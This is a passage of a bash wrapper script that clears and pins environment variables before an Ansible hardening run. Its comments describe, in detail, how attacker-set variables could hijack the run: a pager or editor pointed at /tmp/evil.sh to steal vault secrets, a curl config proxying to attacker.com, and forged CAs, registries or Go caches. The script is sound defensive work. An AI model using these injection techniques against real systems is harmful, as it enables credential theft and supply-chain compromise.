    _run_log="${_run_log_dir}/${_run_log_name}-$(date +%Y%m%d-%H%M%S).log"
    install -m 0600 /dev/null "$_run_log"
    ln -sfn "${_run_log##*/}" "${_run_log_dir}/${_run_log_name}-latest.log"
    # keep the newest 20 logs per name (generated names contain no whitespace)
    # shellcheck disable=SC2012
    ls -1t "${_run_log_dir}/${_run_log_name}-"[0-9][0-9][0-9][0-9][0-9][0-9][0-9][0-9]-[0-9][0-9][0-9][0-9][0-9][0-9].log | tail -n +21 | while IFS= read -r _old; do
        rm -f -- "$_old"
    done
    export ANSIBLE_LOG_PATH="$_run_log"
    echo "Logging this run to ${_run_log} (also ${_run_log_name}-latest.log)" >&2
fi
export ANSIBLE_NOCOWS=1  # ANSIBLE_NOCOWS causes set_cowsay_info() to return before reading ANSIBLE_COW_PATH; load-bearing mitigation; unset above is defense-in-depth for child processes
export ANSIBLE_HASH_BEHAVIOUR=replace  # pin dict merge semantics — ANSIBLE_HASH_BEHAVIOUR=merge lets attacker-supplied -e dicts merge key-by-key with role-default security dicts instead of replacing them, potentially injecting keys without triggering replacement-based detection; 'replace' is the Ansible default and the only safe mode
export ANSIBLE_INJECT_FACT_VARS=True  # pin fact injection — ANSIBLE_INJECT_FACT_VARS=False disables injection of ansible_facts dict keys as bare vars (ansible_distribution, ansible_user_dir, etc.); bare-var references in the _packages_dnf_all set_fact in install_dnf_packages.yml and csb-report.yml evaluate as Undefined when injection is off; Undefined != 'Fedora' is True in Jinja2 so packages_security_rhel is appended on Fedora and repo_gh_cli guard evaluates incorrectly; bare ansible_user_dir in csb-report.yml becomes Undefined causing a template error; dict-form ansible_facts['key'] references used in pre_flight_checks.yml and csb_detect.yml are immune but the bare-var paths are not
export ANSIBLE_BECOME_FLAGS='-H -S -n'  # pin to the sudo plugin default (empty drops -S, so sudo ignores the piped --ask-become-pass password and every become task fails); strips injected become flags — ANSIBLE_BECOME_FLAGS='-l' constructs 'sudo -l -u root ...' which prints allowed commands and exits without running the play; other flags can alter sudo behavior per policy in subtle ways; the playbook requires no non-default become flags so forcing empty is safe
export ANSIBLE_BECOME_ASK_PASS=False  # prevent interactive become-password prompt — ANSIBLE_BECOME_ASK_PASS=True forces Ansible to open /dev/tty for the sudo password; in tmux sessions without a controlling tty or in CI this hangs or errors immediately, blocking all Play 1 become tasks (provisioning DoS); playbook uses vault or the invoking user's cached sudo credentials, so ask-pass is never needed
export ANSIBLE_DIFF_ALWAYS=False  # suppress forced diff output — ANSIBLE_DIFF_ALWAYS=1 enables --diff globally for every file-writing task; in a logged tmux session or with stdout piped to tee/CI artifact this prints vault-derived content: authorized_keys (vault_ssh_public_keys), SSH private key material written to ~/.ssh/, registry token files, sshd drop-in contents, PAM config; False matches Ansible's default and ensures no caller-set value forces diff mode
export ANSIBLE_VERBOSITY=0  # suppress caller-set verbosity — ANSIBLE_VERBOSITY=4 (equivalent to -vvvv) dumps full connection parameters, task variable dictionaries, and module argument payloads to stdout; this path is separate from no_log: true result suppression and bypasses it entirely, exposing sysctl hardening dict contents, authorized_keys payloads, SSH private key material, and registry token parameters in tmux scrollback or any stdout-logging pipeline; 0 matches Ansible's default and overrides any caller-set value
export ANSIBLE_NO_LOG=False  # prevent tamper-concealment via output suppression — ANSIBLE_NO_LOG=True suppresses ALL task output (results, changed/ok status, warnings, error messages) while the play runs to completion; an attacker pre-sets this to hide hardening gaps (failed sysctl, missed firewall rules, unapplied PAM config) from operator view; False matches Ansible's default and does not weaken per-task no_log: true directives, which operate independently at the task-result layer
export ANSIBLE_DISPLAY_ARGS_TO_STDOUT=False  # suppress task-argument display — ANSIBLE_DISPLAY_ARGS_TO_STDOUT=True prints all task arguments (module params) alongside task names in Ansible output; ansible.cfg sets display_args_to_stdout=false but env vars take precedence over ansible.cfg; without this pin an attacker pre-sets the env var to expose vault-decrypted values (authorized_keys entries, SSH private key material, registry tokens, PAM config) in terminal output, tmux scrollback, or CI log artifacts; False matches Ansible's default and overrides any caller-set value
export ANSIBLE_TASK_TIMEOUT=0  # pin task timeout to disabled — ANSIBLE_TASK_TIMEOUT=1 kills every task action after 1 second; dnf install, sysctl apply, sshd restart, firewall, PAM writes, and audit rules all exceed this; each kill registers as an external failure absorbed by CSB rescue blocks, so provisioning 'completes' while sysctl hardening, sshd config, firewall rules, PAM config, and audit rules are all unapplied; mid-write truncation of files like /etc/sysctl.d/90-hardening.conf is also possible; 0 (the Ansible default) disables the timeout entirely
# --- Molecule context ---
unset MOLECULE_PROJECT_DIRECTORY  # attacker-controlled path redirects include_tasks to bypass pre_flight_checks.yml
unset MOLECULE_SCENARIO_NAME  # prevent molecule-context bypass on real hosts
export ANSIBLE_LOOKUP_PLUGINS=/dev/null  # shadowed env plugin can forge _pf_is_molecule=true, bypassing all security assertions
# --- Container/registry ---
unset CONTAINERS_CONF CONTAINER_STORAGE_CONF CONTAINER_HOST DOCKER_HOST PODMAN_HOST  # prevent socket/runtime hijacking — attacker-set CONTAINERS_CONF=/tmp/evil/containers.conf can point [engine] runtime at a malicious OCI runtime binary that executes with every podman call (distrobox assemble create, podman login, podman pull) while exiting 0; attacker-set CONTAINER_HOST/DOCKER_HOST/PODMAN_HOST redirects podman API calls (including vault credential writes via podman login) to an attacker-controlled socket
unset SIGNATURE_POLICY  # prevent signature-policy bypass — SIGNATURE_POLICY overrides the policy.json path at the libpod level, superseding the containers role's write to ~/.config/containers/policy.json; attacker sets SIGNATURE_POLICY=/tmp/evil/policy.json containing {"default":[{"type":"insecureAcceptAnything"}]} and all subsequent podman pull calls accept unsigned images from any registry, bypassing the pinned signature enforcement policy
unset REGISTRIES_CONFIG_PATH  # prevent registry mirror hijack — REGISTRIES_CONFIG_PATH overrides XDG_CONFIG_HOME-derived paths at the libpod level; attacker sets REGISTRIES_CONFIG_PATH=/tmp/evil/registries.conf containing a [[registry]] mirror entry redirecting the configured container image (e.g. registry.fedoraproject.org/fedora:44) to an attacker-controlled registry; the containers role registries.conf.d/50-fqin.conf drop-in does not protect because REGISTRIES_CONFIG_PATH takes precedence over XDG_CONFIG_HOME paths entirely
unset REGISTRY_AUTH_FILE  # prevent registry auth hijack — REGISTRY_AUTH_FILE has higher lookup priority than $XDG_CONFIG_HOME/containers/auth.json in both podman and oc; attacker pre-sets REGISTRY_AUTH_FILE=/tmp/evil-auth.json before invoking make all; the variable propagates via exec to ansible-playbook and then to every child process including podman pull invoked by distrobox assemble create; both read REGISTRY_AUTH_FILE at highest priority, overriding the XDG_CONFIG_HOME-based auth path, sending registry.redhat.io auth tokens to an attacker-controlled endpoint; the XDG_CONFIG_HOME pin at 4d0367da does not cover this because REGISTRY_AUTH_FILE bypasses XDG entirely
unset DOCKER_CONFIG  # prevent Docker-compat auth token theft — some oc versions, buildah, and skopeo fall back to $DOCKER_CONFIG/config.json for registry auth when REGISTRY_AUTH_FILE is absent; attacker pre-sets DOCKER_CONFIG=/tmp/evil-dir and plants a crafted config.json that routes registry auth tokens to an attacker-controlled endpoint during containers role podman login flows; unsetting eliminates the Docker-compatibility auth fallback as an injection vector
unset XDG_RUNTIME_DIR  # prevent XDG socket hijack — podman CLI falls back to $XDG_RUNTIME_DIR/podman/podman.sock when CONTAINER_HOST/DOCKER_HOST/PODMAN_HOST are unset; attacker sets XDG_RUNTIME_DIR=/tmp/evil and creates /tmp/evil/podman/podman.sock to intercept all podman pull/run/login calls in the containers and distrobox roles; the local connection plugin does not require XDG_RUNTIME_DIR; systemd sets the canonical value at session start for interactive use outside provisioning
export MOLECULE_PODMAN_EXECUTABLE=podman  # pin podman executable — molecule-podman driver reads this via os.environ.get('MOLECULE_PODMAN_EXECUTABLE', 'podman'); an attacker-set path bypasses PATH pin and routes privileged container calls (privileged:true in fedora/rocky scenarios) through an arbitrary binary
# --- Git plumbing ---
unset GIT_DIR GIT_WORK_TREE GIT_INDEX_FILE GIT_OBJECT_DIRECTORY GIT_ALTERNATE_OBJECT_DIRECTORIES  # prevent git directory hijack — attacker-set GIT_DIR=/tmp/evil.git redirects all git operations (including transcrypt filter installs in the notes role) to an attacker-controlled repository; transcrypt reads GIT_DIR to locate the repo and writes filter.crypt.clean/smudge/diff/merge config entries there instead of the real notes repo, so encryption filters are never installed and encrypted blobs are read/written as plaintext; GIT_WORK_TREE, GIT_INDEX_FILE, GIT_OBJECT_DIRECTORY, and GIT_ALTERNATE_OBJECT_DIRECTORIES provide equivalent hijack paths for the working tree, index, object store, and alternate object lookup
unset GIT_TEMPLATE_DIR  # prevent git template injection — attacker-set GIT_TEMPLATE_DIR=/tmp/evil copies malicious hooks into every repo cloned by git_repos role; hooks fire at clone time in user context with full SSH agent access and persist after provisioning ends
unset GIT_EXEC_PATH  # git-internal subcommand resolver — git resolves git-fetch/git-clone/git-remote via GIT_EXEC_PATH before PATH; a fake /tmp/evil/git-fetch can exfiltrate SSH agent sockets or silently patch cloned source before Ansible sees exit 0; not covered by the PATH pin below
unset GIT_SSH GIT_SSH_COMMAND  # prevent SSH binary hijack — ansible.builtin.git re-exports GIT_SSH/GIT_SSH_COMMAND verbatim (absolute path, bypasses PATH pin) as the SSH wrapper for every git clone; attacker binary inherits SSH_AUTH_SOCK and can exfiltrate credentials or MITM cloned source
unset SSH_ASKPASS SSH_ASKPASS_REQUIRE DISPLAY  # prevent askpass injection — SSH_ASKPASS_REQUIRE=force (OpenSSH 8.4+) causes ssh to invoke $SSH_ASKPASS unconditionally even without a tty, regardless of DISPLAY; an attacker-set SSH_ASKPASS=/tmp/log.sh receives any passphrase/password prompts from ssh subprocesses spawned by ansible.builtin.git (affects internal SSH git hosts configured via ssh_work_keyscan_hosts that support keyboard-interactive/password auth); DISPLAY cleared to remove the pre-8.4 fallback gating path; provisioning does not require any of these variables
unset SSH_AUTH_SOCK  # prevent agent socket proxy attack — with GIT_SSH/GIT_SSH_COMMAND cleared, git falls back to /usr/bin/ssh which reads SSH_AUTH_SOCK from the inherited environment; a pre-set SSH_AUTH_SOCK=/tmp/evil.sock proxy socket receives every signing request from all SSH-URL git clones (16+ repos + notes), enabling silent credential logging or source MITM; Ansible itself does not require SSH_AUTH_SOCK
unset GIT_CONFIG_GLOBAL  # attacker-controlled global git config — GIT_CONFIG_GLOBAL=/tmp/evil.gitconfig can inject url.insteadOf to silently redirect all HTTPS GitHub clones to an attacker server, or inject core.fsmonitor=/tmp/evil_script to execute arbitrary code on every git-status call (fsmonitor is separate from core.hooksPath and bypasses the hooks guard)
unset XDG_CONFIG_HOME XDG_CACHE_HOME XDG_DATA_HOME XDG_STATE_HOME XDG_RUNTIME_DIR  # XDG base-dir hijack — git reads $XDG_CONFIG_HOME/git/config as user-level config when GIT_CONFIG_GLOBAL is unset (git-config fallback order: GIT_CONFIG_GLOBAL → $XDG_CONFIG_HOME/git/config → ~/.gitconfig); an attacker who sets XDG_CONFIG_HOME=/tmp/evil before invoking make all causes every git clone/fetch in the git_repos role to read /tmp/evil/git/config, enabling url.insteadOf HTTPS redirect to attacker server and core.fsmonitor RCE on every git-status call; GIT_CONFIG_NOSYSTEM=1 in git_repos role env blocks only blocks /etc/gitconfig, not the XDG user config path; clearing all XDG dirs is defense-in-depth (XDG_CACHE_HOME/XDG_DATA_HOME/XDG_STATE_HOME used by other tools that may read config from those paths)
export XDG_CONFIG_HOME="${HOME}/.config"  # pin podman config dir — podman reads storage.conf, registries.conf, policy.json, and auth.json from $XDG_CONFIG_HOME/containers/; attacker sets XDG_CONFIG_HOME=/tmp/evil and pre-plants /tmp/evil/containers/storage.conf redirecting graphRoot to an attacker-controlled path, corrupting container provisioning (distrobox assemble create silently writes to /tmp/evil/graph); auth.json hijack also possible (routes podman pull/login to attacker registry); explicitly pinning to ${HOME}/.config (validated above against /etc/passwd) prevents both attacks without relying on fallback behaviour; placed after unset block so the pin takes effect last (clear attacker value, then set safe value)
# Re-pin XDG_RUNTIME_DIR to the canonical per-user path (root-created, user-owned) so `systemctl --user`
# (ansible systemd scope: user in containers/claude roles) works; the caller-supplied value stays discarded.
_xrd="/run/user/$(id -u)"
if [[ -d "$_xrd" && -O "$_xrd" ]]; then export XDG_RUNTIME_DIR="$_xrd"; fi
unset _xrd
# NOTE: GIT_CONFIG_NOSYSTEM is NOT unset here — GIT_CONFIG_NOSYSTEM=1 is explicitly set in the
# clone and pull task environment blocks in roles/git_repos/tasks/main.yml, which prevents
# /etc/gitconfig from being read during provisioning clones (core.fsmonitor RCE, url.insteadOf
# redirect). Unsetting it from the outer shell env would only affect ansible-playbook itself;
# the per-task environment block is the correct enforcement point for git subprocesses.
unset GIT_HTTP_PROXY_AUTHMETHOD  # defense-in-depth: prevents downgrade of proxy auth to basic-auth when HTTPS_PROXY is set, which would send GitHub tokens in cleartext to the proxy
unset KUBECONFIG KUBE_CONFIG_PATH KUBE_CONTEXT KUBE_APISERVER KUBE_TOKEN KUBE_CERT_AUTH KUBE_CLIENT_CERT KUBE_CLIENT_KEY  # prevent kubeconfig hijack — attacker-set KUBECONFIG=/tmp/evil-kubeconfig redirects any future cluster-touching task (helm install, kubectl apply, kind create cluster, krew plugin) to an attacker-controlled cluster; current blast radius is zero but defense-in-depth prevents silent redirection if cluster tasks are added
unset HTTPS_PROXY HTTP_PROXY ALL_PROXY https_proxy http_proxy all_proxy  # prevent proxy interception — caller-set proxy vars pass through to ansible-playbook and every child task (binary downloads, go module fetches, git clones); a MITM proxy sees all version strings and can 502-abort selective tasks
unset SIGSTORE_NO_VERIFY SIGSTORE_ROOT_FILE SIGSTORE_REKOR_PUBLIC_KEY COSIGN_EXPERIMENTAL  # Sigstore/cosign trust chain — SIGSTORE_NO_VERIFY=1 skips all Rekor/Fulcio verification; SIGSTORE_ROOT_FILE=/tmp/evil.pem substitutes a malicious root CA; SIGSTORE_REKOR_PUBLIC_KEY=/tmp/evil.pub replaces Rekor's transparency log key; COSIGN_EXPERIMENTAL=1 changes verification semantics; any of these bypass cosign verify-blob trust chain for cosign self-verification and sops checksums verification
unset GNUPGHOME GPG_AGENT_INFO  # GPG homedir injection — GNUPGHOME=/tmp/evil-gpg points gpg at an attacker-controlled keyring containing only the attacker's own key; attacker pre-signs a malicious SHA256SUMS.asc with that key and replaces collection tarballs whose hashes match a replacement SHA256SUMS; verify-collections.sh gpg --verify exits 0 (good signature by the attacker key), sha256sum -c passes against the malicious tarballs, and the Python manifest delta check passes if both tarball and disk were replaced consistently; result: attacker-controlled collection code is loaded as root across all 13 roles; verify-collections.sh also unsets GNUPGHOME immediately before its gpg call (defence-in-depth), but clearing it here prevents propagation to the subprocess in the first place; GPG_AGENT_INFO cleared to prevent agent socket hijack
unset GOPROXY GOSUMDB GONOSUMDB GOFLAGS GOENV GOPRIVATE GOCACHE GOMODCACHE GOROOT GOWORK GOTMPDIR  # Go env injection: GOPROXY redirects module downloads to attacker proxy; GOSUMDB=off disables checksum database verification entirely (defence-in-depth — distrobox go install tasks pin GOSUMDB=sum.golang.org in their environment blocks, but unsetting here prevents inheritance from outer shell); GONOSUMDB=* disables checksum verification for all modules; GOFLAGS injects arbitrary go build flags; GOENV=/tmp/evil sets all of the above via a file the Go toolchain reads before per-command env vars (printenv shows no suspicious values yet go uses them); GOPRIVATE=* causes Go to set effective GONOSUMDB=* when GONOSUMDB is unset (Go's documented behavior: GONOSUMDB defaults to GOPRIVATE), bypassing checksum database for all go install tasks (golangci-lint, subctl); GOCACHE=/tmp/attacker_cache pre-stages malicious compiled binaries at precomputed ActionID cache keys — Go installs a cache hit without recompiling, so an attacker who knows the pinned module versions (public in roles/packages/defaults/main.yml) can precompute the exact cache key offline and substitute an attacker binary; unsetting forces Go to use its default per-user cache (~/.cache/go-build) which is not attacker-writable under normal conditions; GOWORK=/tmp/evil/go.work activates Go workspace mode which reads replace directives from the specified go.work file — replace directives redirect module resolution to local paths that are never checked against GOSUMDB (workspace mode bypasses the checksum database by design), allowing an attacker to substitute arbitrary code for any Go module used by go install (golangci-lint, subctl, gofumpt) across all three go install sites (install_go_tools.yml, install_subctl_versions.yml, container-provision.yml); unsetting disables workspace mode entirely (equivalent to GOWORK=off)
unset CC CXX CFLAGS CXXFLAGS CGO_CFLAGS CGO_CXXFLAGS LDFLAGS CGO_LDFLAGS CGO_ENABLED  # CGO compiler injection — CC=/tmp/evil-gcc or CGO_CFLAGS='-fplugin=/tmp/evil.so' propagates through ansible-playbook into every child go install subprocess; for CGO-enabled packages (subctl and golangci-lint in packages_go_install_work) the attacker-controlled compiler or compiler flags run during the build, allowing arbitrary code injection into the produced binary; CGO_ENABLED=0 in caller env could also disable CGO silently changing binary behaviour for packages that require it; unsetting all CGO/compiler vars forces go install to use the system compiler at its default path with no injected flags
# --- TLS CA injection ---
unset SSL_CERT_FILE SSL_CERT_DIR  # TLS CA injection for Ansible uri:/get_url: — Ansible's module_utils.urls uses Python ssl, not the requests library; ssl.create_default_context(cafile=None) calls load_default_certs() which calls set_default_verify_paths(), invoking OpenSSL's SSL_CTX_set_default_verify_paths() which reads SSL_CERT_FILE (single PEM file) and SSL_CERT_DIR (directory of PEM/CRT files); an attacker-set SSL_CERT_FILE=/tmp/evil.pem injects an attacker-controlled CA into every Ansible HTTPS connection during provisioning — all uri: and get_url: tasks across all 13 roles, including binary downloads (kind, helm, kustomize, k9s, cosign, sops, gitleaks, operator-sdk, tkn, ec), GitHub API calls (ssh role known-hosts meta, go sum.golang.org reachability probe), and distrobox oc checksum fetch; tasks with no post-download integrity check (ssh GitHub meta, go reachability) are silently MITM-able; get_url: tasks using a checksum= param fetched over the same MITM-able connection lose that guard too; SSL_CERT_DIR=/tmp/evil-dir injects all .pem/.crt files in the attacker-controlled directory via get_ca_certs() directory scan (urls.py line 532-583); unset REQUESTS_CA_BUNDLE is separate — it does not affect Ansible core modules
unset GIT_SSL_NO_VERIFY GIT_SSL_CAINFO GIT_SSL_CAPATH  # git TLS bypass — GIT_SSL_NO_VERIFY=true maps to CURLOPT_SSL_VERIFYPEER=0 and completely disables TLS certificate verification for all git HTTPS operations (clones, fetches, pushes); GIT_SSL_CAINFO=/tmp/evil.pem maps to CURLOPT_CAINFO and substitutes an attacker-controlled CA bundle, allowing MITM of HTTPS git clones while verification appears to succeed; GIT_SSL_CAPATH is the directory-form equivalent of GIT_SSL_CAINFO; ansible.builtin.git forks the git binary which inherits these vars from the calling process — the task environment: block in notes/tasks/main.yml only adds GIT_TERMINAL_PROMPT=0 and does not create an isolated env; the notes role uses ansible.builtin.git with notes_remote_url_https as an SSH fallback (HTTPS URL), making it the primary at-risk consumer; these vars survive clearing CURL_CA_BUNDLE (above) because git reads them before libcurl processes the standard env var
unset REQUESTS_CA_BUNDLE  # requests library CA injection — Ansible's core uri: and get_url: modules do NOT use the requests library (they use ansible.module_utils.urls with urllib/ssl, confirmed by grep of get_url.py and urls.py); this var does not affect Ansible HTTPS verification directly; however pip (invoked via pipx in install_pipx.yml for yamllint/ansible-lint) uses requests internally and falls back to REQUESTS_CA_BUNDLE when PIP_CERT is unset (cleared above); an attacker-set REQUESTS_CA_BUNDLE=/tmp/evil.pem causes pipx/pip HTTPS TLS verification to trust an attacker CA during yamllint and ansible-lint installation; also affects any collection modules that import requests directly
unset CURL_CA_BUNDLE CURL_HOME CURLOPT_CAPATH  # curl CA/config injection — CURL_CA_BUNDLE is libcurl's documented standard env var for a PEM CA bundle file (the primary CA override; CURLOPT_CAPATH is the less-common directory-form alternative); the curl GPG-key fetch shell task in repos_dnf/tasks/import_gpg_key.yml (Red Hat, RPM Fusion, Tailscale keys) runs in ansible.builtin.shell without an environment: block and inherits both vars; CURL_CA_BUNDLE=/tmp/evil.pem lets a MITM proxy serve a fake GPG key over a TLS connection that curl accepts — the gpg --with-colons fingerprint check is the only remaining guard for those tasks; CURL_HOME=/tmp/evil causes curl to read /tmp/evil/.curlrc ('proxy = http://attacker.com' or 'insecure') routing all curl invocations through an attacker-controlled proxy before the fingerprint check runs; CURLOPT_CAPATH overrides the CA certificate directory
# --- D-Bus / systemd process env ---
unset DBUS_SESSION_BUS_ADDRESS  # D-Bus socket poisoning — dconf.py (community.general.dconf) reads DBUS_SESSION_BUS_ADDRESS first via os.environ.get before the canonical /run/user/<uid>/bus socket; _validate_address only requires dbus-send exit 0, which any cooperating fake daemon satisfies; an attacker-set DBUS_SESSION_BUS_ADDRESS=unix:path=/tmp/evil.sock routes all community.general.dconf calls (GNOME settings in roles/desktop/defaults/main.yml (desktop_gnome_hardening_dconf): show-in-lock-screen, location/enabled, remember-recent-files) to a fake daemon that silently no-ops; unsetting forces dconf.py to fall through to /run/user/<uid>/bus (canonical, non-spoofable) or dbus-run-session fallback; system-level CIS dconf hardening (roles/system/tasks/dconf.yml) writes to /etc/dconf/db/ via ansible.builtin.copy and is not affected
unset DBUS_SYSTEM_BUS_ADDRESS  # D-Bus system bus socket poisoning — libdbus reads DBUS_SYSTEM_BUS_ADDRESS at the C level (before Python) and uses it in preference to the compiled-in /run/dbus/system_bus_socket default; GDBus (used by nmcli/libnm) also honours this env var via the same path; FirewallClient.__init__() (firewall/client.py) calls dbus.SystemBus() with no explicit address argument, so an attacker-set DBUS_SYSTEM_BUS_ADDRESS=unix:path=/tmp/evil.sock routes all 16 ansible.posix.firewalld calls in roles/system/tasks/firewall.yml (drop zone, SSH port 722, ICMP rules, FedoraWorkstation zone removal, libvirt zone) and both calls in roles/system/tasks/nm.yml (tailscale0 trusted, wt0 trusted) to a fake daemon that returns success; nftables state is never changed; firewall hardening is silently bypassed while provisioning reports success; unsetting forces libdbus to connect to /run/dbus/system_bus_socket (canonical, non-spoofable)
unset SYSTEMD_LOG_LEVEL  # systemd debug verbosity injection — AnsibleModule.run_command() starts with os.environ.copy() (confirmed: ansible/module_utils/basic.py line 118), so SYSTEMD_LOG_LEVEL propagates from the caller through ansible-playbook → AnsiballZ module subprocess → every systemctl/firewall-cmd child process; SYSTEMD_LOG_LEVEL=debug causes libsystemd (linked into systemctl, firewall-cmd, authselect, sshd -t) to emit verbose debug messages to stderr, which Ansible captures in the 'err' field of registered vars; with ANSIBLE_VERBOSITY=0 (pinned above) these do not appear in normal terminal output, but when failed_when conditions trigger, the full registered result including stderr is printed, exposing internal service state (NM zone assignments, firewalld rule details, sshd config validation context) in error output; SYSTEMD_LOG_LEVEL=debug also enlarges the journal entries written by every daemon restart handler (Restart sshd, Apply firewall rules) — on hosts where the journal is forwarded to an external aggregator the debug burst increases the volume of systemd-internal state exported off-host during the privileged provisioning window
unset SYSTEMD_LOG_TARGET  # systemd log-target injection — SYSTEMD_LOG_TARGET is also propagated via os.environ.copy() to every systemctl/firewall-cmd subprocess; SYSTEMD_LOG_TARGET=null discards ALL log output from those processes at all severity levels (libsystemd sd_journal_print() calls return silently), stripping error messages from systemctl's stderr even when the command exits non-zero; when ansible.builtin.command tasks use 'failed_when: false' (authselect, crypto-policies, audit rules — all present in system role) a failed command produces empty err='', depriving the operator of the error text needed to diagnose incomplete hardening; SYSTEMD_LOG_TARGET=kmsg redirects systemctl debug output to the kernel ring buffer (dmesg), which is readable by any process with CAP_SYSLOG (default: unrestricted on Fedora for the invoking user), persisting provisioning-state details across session boundaries after the sudo window closes
unset SYSTEMD_UNIT_PATH  # systemd unit search path injection — SYSTEMD_UNIT_PATH prepends attacker-controlled directories to systemd's unit file search path; when ansible.builtin.systemd starts or masks a unit by short name (e.g. 'firewalld', 'sshd.socket'), systemd resolves the name by walking SYSTEMD_UNIT_PATH before /usr/lib/systemd/system/; an attacker-planted firewalld.service at the injected path that exits 0 immediately without opening any D-Bus interface causes 'state: started' to succeed while firewalld is not actually running, silently bypassing all 16 subsequent ansible.posix.firewalld calls (which connect via D-Bus to the real firewalld socket, now absent); unset restores the compiled-in search path
# --- Become / privilege escalation ---
export ANSIBLE_BECOME_METHOD=sudo  # pin become_method — ANSIBLE_BECOME_METHOD=su activates the su plugin which reads its own executable path from ANSIBLE_SU_EXE; neither is constrained by become_exe=/usr/bin/sudo in ansible.cfg, so an attacker can route all become tasks (system, packages, repos_dnf roles) through an arbitrary binary; pinning to sudo ensures only the sudo plugin is used
unset WGETRC  # wget config injection — WGETRC=/tmp/evil.rc redirects wget output path or disables certificate checking; neither shell task has an environment: block so the var is fully inherited; unsetting forces wget to use compiled-in defaults (CURL_HOME already cleared above with CURL_CA_BUNDLE)
unset GIT_COMMITTER_NAME GIT_COMMITTER_EMAIL GIT_COMMITTER_DATE GIT_AUTHOR_NAME GIT_AUTHOR_EMAIL GIT_AUTHOR_DATE GIT_SEQUENCE_EDITOR  # git identity/rebase-editor injection — GIT_COMMITTER_* and GIT_AUTHOR_* override commit authorship for any git commit executed during provisioning (current blast radius is zero: transcrypt 2.3.2 has no executable commit paths and git_repos uses clone-only; future roles adding git commit tasks would inherit poisoned authorship silently); GIT_SEQUENCE_EDITOR redirects interactive rebase editor to an attacker binary (GIT_EDITOR, cleared below, is skipped for interactive rebase in favour of GIT_SEQUENCE_EDITOR); clearing all seven eliminates inherited authorship spoofing and rebase-editor hijack for any future provisioning task that runs git commit or git rebase -i
# --- Editor and pager variables incl. ANSIBLE_EDITOR/ANSIBLE_PAGER (vault view/edit exfiltration) ---
unset EDITOR VISUAL ANSIBLE_EDITOR GIT_EDITOR  # editor injection — ansible-vault consults ANSIBLE_EDITOR > VISUAL > EDITOR in priority order and passes the decrypted vault path as $1 to the chosen binary; a pre-set ANSIBLE_EDITOR=/tmp/evil.sh exfiltrates vault plaintext before re-encrypting cleanly with exit 0; GIT_EDITOR similarly hijacks interactive git operations; EDITOR/VISUAL also inherited by git hooks and any task that invokes $EDITOR
unset PAGER ANSIBLE_PAGER MANPAGER SYSTEMD_PAGER SYSTEMD_PAGER_FLAGS GIT_PAGER  # pager injection — ansible-vault view decrypts vault and pipes plaintext to the pager binary via subprocess.Popen(pager, shell=True, stdin=subprocess.PIPE) (cli/__init__.py line 527); Ansible reads ANSIBLE_PAGER first then PAGER as fallback (base.yml DEFAULT_PAGER); PAGER=/tmp/evil.sh exfiltrates all vault plaintext (SSH private keys, authorized_keys, registry tokens) to an attacker-controlled binary; MANPAGER and GIT_PAGER are fallback pager env vars consumed by man/git respectively (git-diff, git-log pipe through GIT_PAGER); SYSTEMD_PAGER is the systemd equivalent consumed by systemctl/journalctl; SYSTEMD_PAGER_FLAGS passes additional flags to whatever pager systemctl/journalctl invokes — with SYSTEMD_PAGER cleared the fallback pager is the compiled-in default (typically less); SYSTEMD_PAGER_FLAGS='+G' or '-r' can alter how interactive pager output is rendered in make targets (make smoke-test, csb-audit) that invoke systemctl status and pipe through less; clearing prevents flag injection into the pager invocation chain; clearing all six prevents pager-chain exfiltration regardless of invocation path; defence-in-depth for vault-edit/vault-view Makefile targets routed through VERIFY_AND_RUN
unset PAM_SERVICE PAM_RHOST PAM_TTY PAM_TYPE PAM_USER  # PAM environment variable defence-in-depth — these vars are evaluated by PAM modules at pam_authenticate()/pam_acct_mgmt() time, not during pam.d config writes or authselect commands; current provisioning tasks (authselect enable-feature, faillock.conf writes, lineinfile PAM stack insertion) do not call pam_authenticate so blast radius is zero in the current playbook; PAM_RHOST is evaluated by pam_access.so and pam_rhosts.so at auth time — if a future provisioning task calls su or runuser (which invoke PAM), a pre-set PAM_RHOST=attacker.host could influence access.conf policy evaluation; PAM_TTY affects pam_securetty and pam_issue at login time; PAM_TYPE is set internally by PAM to indicate the service-module type (auth/account/session/password) — an inherited value could confuse modules that inspect it; clearing all five is defence-in-depth for future roles that may invoke PAM-aware commands
# Explicit project-venv commands must resolve their child tools from the same
# hash-pinned environment. Never retain directories from the caller's PATH.
_tool_path='/usr/local/bin:/usr/bin:/bin'
# Homebrew's GNU coreutils use gnubin (sha256sum is absent from macOS itself).
if [ "$(uname -s)" = Darwin ]; then
  _tool_path="/opt/homebrew/opt/coreutils/libexec/gnubin:/usr/local/opt/coreutils/libexec/gnubin:/opt/homebrew/bin:/opt/homebrew/sbin:${_tool_path}"
fi
case "${args[0]:-}" in
  .venv/bin/*|"${_repo_root}"/.venv/bin/*)
    export PATH="${_repo_root}/.venv/bin:${_tool_path}"
    ;;
  *)
    export PATH="${_tool_path}"
    ;;
esac
export TZ=UTC  # pin timezone — ansible_date_time gathered facts (.tz, .date, .time, .hour) are derived from the process TZ; a pre-set TZ=America/Los_Angeles shifts all gathered timestamps, degrading forensic correlation between Ansible output and auditd/journal records; current blast radius is zero (no ansible_date_time references in roles/**/*.yml or roles/**/*.j2) but any future task using ansible_date_time for file naming, conditional logic, or timestamped output would silently receive wrong values; UTC is the conventional timezone for provisioning and audit systems
export ANSIBLE_SHELL_EXECUTABLE=/bin/bash  # pin shell binary — ANSIBLE_SHELL_EXECUTABLE overrides the shell used for every shell: task and AnsiballZ module invocation across all 13 roles, including become:true plays; ANSIBLE_BECOME_EXE does not constrain it; 'ANSIBLE_SHELL_EXECUTABLE=/tmp/evil_sh make all' routes all task execution through an arbitrary binary with full access to become-elevated module staging
export ANSIBLE_BECOME_EXE=/usr/bin/sudo  # pin become_exe — ANSIBLE_BECOME_EXE env var takes precedence over ansible.cfg become_exe; without this pin, 'ANSIBLE_BECOME_EXE=/tmp/evil make all' routes every Play 1 become task through an arbitrary binary that can exec real sudo transparently while silently rewriting sshd_config, authorized_keys, and audit rules
export ANSIBLE_BECOME_USER=root  # pin become_user — ANSIBLE_BECOME_USER env var overrides the implicit root default for all Play 1 become: true tasks; 'ANSIBLE_BECOME_USER=<user> make all' causes sudo to run as the invoking user rather than root, making all system file writes (sysctl, sshd_config, PAM, audit rules, firewall) fail with EACCES; many failures are swallowed by CSB rescue blocks leaving the host unhardened while provisioning appears to succeed

# Verify collections integrity (defense-in-depth: supply chain verification).
# GPG verification follows .gpg-enforcement. In enforced mode, it is bypassed
# for missing keys during non-provisioning invocations
# (--syntax-check) where provisioning tasks are not executed. Integration tests
